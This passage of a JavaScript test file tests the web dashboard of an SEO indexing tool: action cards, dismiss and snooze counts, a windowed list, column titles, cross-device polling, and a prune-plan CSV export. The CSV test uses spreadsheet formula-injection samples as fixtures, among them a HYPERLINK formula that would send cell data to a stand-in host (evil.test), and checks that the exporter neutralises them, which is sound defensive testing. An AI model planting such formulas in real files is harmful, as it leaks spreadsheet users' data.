    state.url_state = [{ url: stored, site, ignored: 0, requested_at: iso(Date.now() - 7 * 86400e3), note: null, updated_at: iso(Date.now() - 7 * 86400e3) }];
  });
  const key = `keywords:${site}:thin`;
  const model = () => vm.runInThisContext("ActionsUI").model();
  assert.equal(model().byKey.get(key).segment, "proposed");
  const a = A.signature();
  S.st.url_state[0] = { ...S.st.url_state[0], ignored: 1, updated_at: iso(Date.now()) };     // ignored in Pages, row replaced in place
  assert.notEqual(A.signature(), a, "the signature sees the ignore");
  assert.deepEqual([model().byKey.get(key).segment, model().byKey.get(key).hidden.via], ["closed", "url"], "no stale memo");
  // 'Stop ignoring the page' on the card: the answer's row (the URL as the server keeps it) replaces the old one.
  NET.override["POST /api/url"] = (body) => json(200, { ok: true, url_state: { url: new URL(body.url).toString(), site: body.site, ignored: 0, updated_at: iso(Date.now()) } });
  try {
    await go("#/actions?status=closed");
    const before = posts("/api/url").length;
    await button("Stop ignoring the page", cardEl(key)).click(); await settle();
    assert.deepEqual(posts("/api/url").slice(before).map((c) => c.body), [{ url, site, action: "unignore" }]);
    assert.equal(S.st.url_state.length, 1, "the row is replaced, not added twice");
    assert.equal(model().byKey.get(key).segment, "proposed", "back in To decide at once");
  } finally { delete NET.override["POST /api/url"]; }
});

test("WD2: a card dismissed or snoozed leaves Today, whose counts, badge and header chip agree; an urgent one stays", async () => {
  await reload(nightData);
  const all = G.needsYou(S.summary, S.st, null, Date.now());
  const need = all.filter((c) => !c.optional).length;
  const urgent = all.find((c) => c.severity === "bad" && c.key !== "site:collapse");
  const urgentCard = AM.cardFor(AM.build(S.summary, S.st, Date.now()), urgent);
  assert.ok(all.some((c) => c.key === "setup" && !c.optional) && urgentCard, "the night has a setup card and an urgent one");
  const counts = () => {
    const needs = document.getElementById("needs-h").parentNode;
    return [needs.querySelector(".chip").textContent, document.getElementById("b-today").textContent,
      app().querySelector(".verdict-text").textContent, document.getElementById("status-chip").textContent];
  };
  const rows = (status) => [{ key: "setup", site: null, status, until: status === "snoozed" ? iso(Date.now() + 3 * 86400e3) : null, updated_at: iso(Date.now()) },
    { key: urgentCard.key, site: urgentCard.site, status: "dismissed", until: null, updated_at: iso(Date.now()) }];
  await go("#/");
  S.view.__today.all = true;                      // every card in the page, not only the first 5
  await go("#/");
  assert.ok(app().querySelector('article[data-key="setup"]'), "the setup card is on Today before it is dismissed");
  assert.deepEqual(counts(), [String(need), String(need), `${need} things need you.`, `${need} need you`]);
  for (const status of ["dismissed", "snoozed"]) {
    S.st.action_state = rows(status);
    await go("#/");
    globalThis.renderChrome();
    assert.equal(app().querySelector('article[data-key="setup"]'), null, `${status}: the setup card left Today`);
    assert.ok(app().querySelector(`article[data-key="${urgent.key}"]`), `${status}: an urgent card is never hidden`);
    assert.deepEqual(counts(), [String(need - 1), String(need - 1), `${need - 1} things need you.`, `${need - 1} need you`], status);
  }
  // Dismissed from Today itself: the card's Evidence sheet carries Snooze and Dismiss (by key, through /api/action).
  S.st.action_state = [];
  await go("#/");
  NET.override["POST /api/action"] = actionServer;
  try {
    clearSheets();
    await button("Evidence", app().querySelector('article[data-key="setup"]')).click(); await settle();
    const before = posts("/api/action").length;
    await button("Dismiss", lastSheet()).click(); await settle();
    assert.deepEqual(posts("/api/action").slice(before).map((c) => c.body), [{ key: "setup", site: null, action: "dismiss" }]);
    assert.equal(app().querySelector('article[data-key="setup"]'), null);
    assert.deepEqual(counts(), [String(need - 1), String(need - 1), `${need - 1} things need you.`, `${need - 1} need you`]);
    clearSheets();
  } finally { delete NET.override["POST /api/action"]; }
});

test("signature() moves with the verification upload and with action_state", async () => {
  await reload();
  const a = A.signature();
  S.summary.verification = { at: "2026-11-30T10:00:00Z", cols: [], rows: [] };
  const b = A.signature();
  S.summary.verification.at = "2026-11-30T11:00:00Z";
  const c = A.signature();
  S.st.action_state = [{ key: "opps:frenchyfab.com", status: "snoozed", until: "2026-12-07T00:00:00Z" }];
  const d = A.signature();
  assert.equal(new Set([a, b, c, d]).size, 4);
});

test("the windowed list: a long list keeps only the cards near the screen", async () => {
  await reload();
  const box = vm.runInThisContext("h")("div", {});
  const items = Array.from({ length: 800 }, (_, i) => i);
  const list = vm.runInThisContext("ActionsUI").vlist(box, items, (i) => vm.runInThisContext("h")("article", { text: `card ${i}` }), { estimate: 168, overscan: 6 });
  const drawn = box.querySelectorAll("article").length;
  assert.ok(drawn > 0 && drawn <= 20, `${drawn} drawn of 800`);
  assert.ok(Number.parseFloat(box.childNodes[2].style.height) > 100000, "the bottom spacer keeps the scroll height");
  list.detach();
});

test("WD1: when the window moves, the cards that stay are never taken out of the page, so a focused one keeps focus", async () => {
  await reload();
  const h_ = vm.runInThisContext("h"), UI = vm.runInThisContext("ActionsUI");
  const frame = () => new Promise((r) => realTimeout(r, 40));
  const box = h_("div", {});
  let scrollY = 0, onScroll = null;
  box.getBoundingClientRect = () => ({ top: -scrollY, height: 0 });
  const add = globalThis.addEventListener;
  globalThis.addEventListener = (type, fn) => { if (type === "scroll") onScroll = fn; };
  let list;
  try { list = UI.vlist(box, Array.from({ length: 300 }, (_, i) => i), (i) => h_("article", {}, h_("button", { type: "button" }, `card ${i}`)), { estimate: 168, overscan: 6 }); }
  finally { globalThis.addEventListener = add; }
  await frame();
  const body = box.childNodes[1];
  const before = list.range;
  const target = body.childNodes.find((n) => n.getAttribute("data-vi") === "6");
  // The browser blurs a focused element the moment it is taken out of the page: count every time that happens to it.
  let parent = target.parentNode, detached = 0;
  Object.defineProperty(target, "parentNode", { configurable: true, get: () => parent, set: (v) => { if (v === null) detached++; parent = v; } });
  scrollY = 10 * 178;                             // ten cards down: some leave at the top, others enter at the bottom
  onScroll(); await frame();
  const after = list.range;
  assert.ok(after[0] > before[0] && after[1] > before[1] && after[0] <= 6, `the window moved and still holds card 6: ${before} -> ${after}`);
  assert.equal(detached, 0, "card 6 stayed in the page the whole time");
  assert.deepEqual(body.childNodes.map((n) => Number(n.getAttribute("data-vi"))), Array.from({ length: after[1] - after[0] }, (_, k) => after[0] + k),
    "every card of the window, in order, once");
  scrollY = 0; onScroll(); await frame();          // and back up
  assert.deepEqual(list.range, before);
  assert.equal(detached, 0);
  assert.deepEqual(body.childNodes.map((n) => Number(n.getAttribute("data-vi"))), Array.from({ length: before[1] }, (_, k) => k));
  list.detach();
});

test("WD5: the prune-plan CSV turns crawled text that starts like a formula into text and quotes a bare CR", async () => {
  const pruneCsv = vm.runInThisContext("pruneCsv");
  const make = URL.createObjectURL;
  let blob = null;
  URL.createObjectURL = (b) => { blob = b; return "blob:x"; };
  try {
    pruneCsv("a.com", [{ decision: "noindex", url: "https://a.com/x", title: '=HYPERLINK("https://evil.test/?d="&A1,"Click")', why: "line1\rline2",
      target: "@SUM(1+1)", bucket: "-2+3", flags: "+cmd", google_clicks_90d: 0, google_impr_90d: 12, bing_clicks: 0, bing_impr: 3, words: 450,
      age_days: 200, inbound_links: 0 },
    { decision: "keep", url: "https://a.com/y", title: " =1+1", why: "\tTabbed", target: null, bucket: "INDEXED", flags: "", google_clicks_90d: 9 }]);
  } finally { URL.createObjectURL = make; }
  const text = (await blob.text()).replace(/^﻿/, "");
  const lines = text.split("\n");
  assert.equal(lines.length, 3, "a CR inside a field never starts a new row");
  assert.equal(lines[1], `noindex,https://a.com/x,"'=HYPERLINK(""https://evil.test/?d=""&A1,""Click"")","line1\rline2",'@SUM(1+1),'-2+3,'+cmd,0,12,0,3,450,200,0`);
  assert.equal(lines[2], "keep,https://a.com/y,' =1+1,'\tTabbed,,INDEXED,,9,,,,,,");
  for (const line of lines.slice(1)) {
    const cells = line.match(/("([^"]|"")*"|[^,]*)(,|$)/g).map((c) => c.replace(/,$/, "").replace(/^"|"$/g, ""));
    assert.ok(cells.every((c) => !/^\s*[=+@-]/.test(c) && !/^[\t\r]/.test(c)), line);
  }
});

test("D4: 601 prune rows keep at most about 60 cards in the page; the bulk count still covers all 601", async () => {
  await reload((summary, state) => { state.prunes = Array.from({ length: 601 }, (_, i) => pruneRow(`p${i}`, "frenchyfab.com")); });
  await go("#/prune?site=frenchyfab.com");
  const cards = app().querySelectorAll("article").length;
  assert.ok(cards > 0 && cards <= 60, `${cards} cards in the page for 601 rows`);
  assert.ok(!button("Show "), "a windowed list has no Show-more pager");
  assert.ok(button("Approve all 601"), "the bulk action counts every row, drawn or not");
  // A short list keeps the pager.
  await reload((summary, state) => { state.prunes = Array.from({ length: 30 }, (_, i) => pruneRow(`s${i}`, "frenchyfab.com")); });
  await go("#/prune?site=frenchyfab.com");
  assert.equal(app().querySelectorAll("article").length, 20);
  assert.ok(button("Show 10 more"));
});

test("D5: the site table says 'Traffic score' (not money), and the Odds title claims a calibrated chance only when it is", async () => {
  const th = (label) => app().querySelectorAll("th").find((x) => x.textContent === label);
  await reload((summary) => { delete summary.model; });
  await go("#/site/tenderatlas.shop");
  assert.ok(!th("Value"), "no 'Value' column");
  assert.equal(th("Traffic score").getAttribute("title"), "5 per click + 0.05 per impression + small bonuses; not money");
  assert.equal(th("Odds").getAttribute("title"), "Estimated chance Google indexes it (model trained on your sites)");
  await reload((summary) => { summary.model = { n: 900, live: { calibrated: false } }; });
  await go("#/site/tenderatlas.shop");
  assert.equal(th("Odds").getAttribute("title"), "Estimated chance Google indexes it (model trained on your sites)");
  await reload((summary) => { summary.model = { n: 900, live: { calibrated: true } }; });
  await go("#/site/tenderatlas.shop");
  assert.equal(th("Odds").getAttribute("title"), "Chance Google's next look (within about a week) finds it indexed, calibrated on recent verdicts");
});

test("D3: a dismissal on another device reaches this one at its next poll, through the state version alone", async () => {
  await reload((summary) => {
    summary.sites.find((s) => s.site === "frenchyfab.com").opportunities = { close_to_top: 2, low_ctr: 0, long_tail: 0, gain: 30,
      top: [{ kind: "close_to_top", src: "google", url: "https://frenchyfab.com/b/", query: "bulldog", pos: 6, impr: 300, gain: 30 }] };
  });
  const stateReads = (from) => NET.calls.slice(from).filter((c) => c.url === "/api/state").length;
  const bump = (etag, rows) => { NET.state = { ...NET.state, action_state: rows }; NET.stateEtag = etag; NET.status = { ...NET.status, state_etag: etag }; };
  try {
    await go("#/actions?kind=growth");
    assert.ok(cardEl("opps:frenchyfab.com"));
    let n = NET.calls.length;
    await A.poll(); await settle();
    assert.equal(stateReads(n), 0, "same version: the poll reads /api/status only");
    // The phone dismissed it: the server's row and version moved.
    bump('"s2-2-1"', [{ key: "opps:frenchyfab.com", site: "frenchyfab.com", status: "dismissed", until: null, updated_at: iso(Date.now()) }]);
    n = NET.calls.length;
    await A.poll(); await settle();
    assert.equal(stateReads(n), 1, "one /api/state read for the new version");
    assert.equal(cardEl("opps:frenchyfab.com"), null, "hidden here too");
    // Restored on the phone: back at the next poll.
    bump('"s2-3-1"', []);
    n = NET.calls.length;
    await A.poll(); await settle();
    assert.equal(stateReads(n), 1);
    assert.equal(AM.build(S.summary, S.st, Date.now()).byKey.get("opps:frenchyfab.com").segment, "proposed");
    await go("#/actions?kind=growth&site=frenchyfab.com"); // the kind list lost 'growth' while it was hidden
    assert.ok(cardEl("opps:frenchyfab.com"));
  } finally { bump('"s2-1-1"', []); }
});
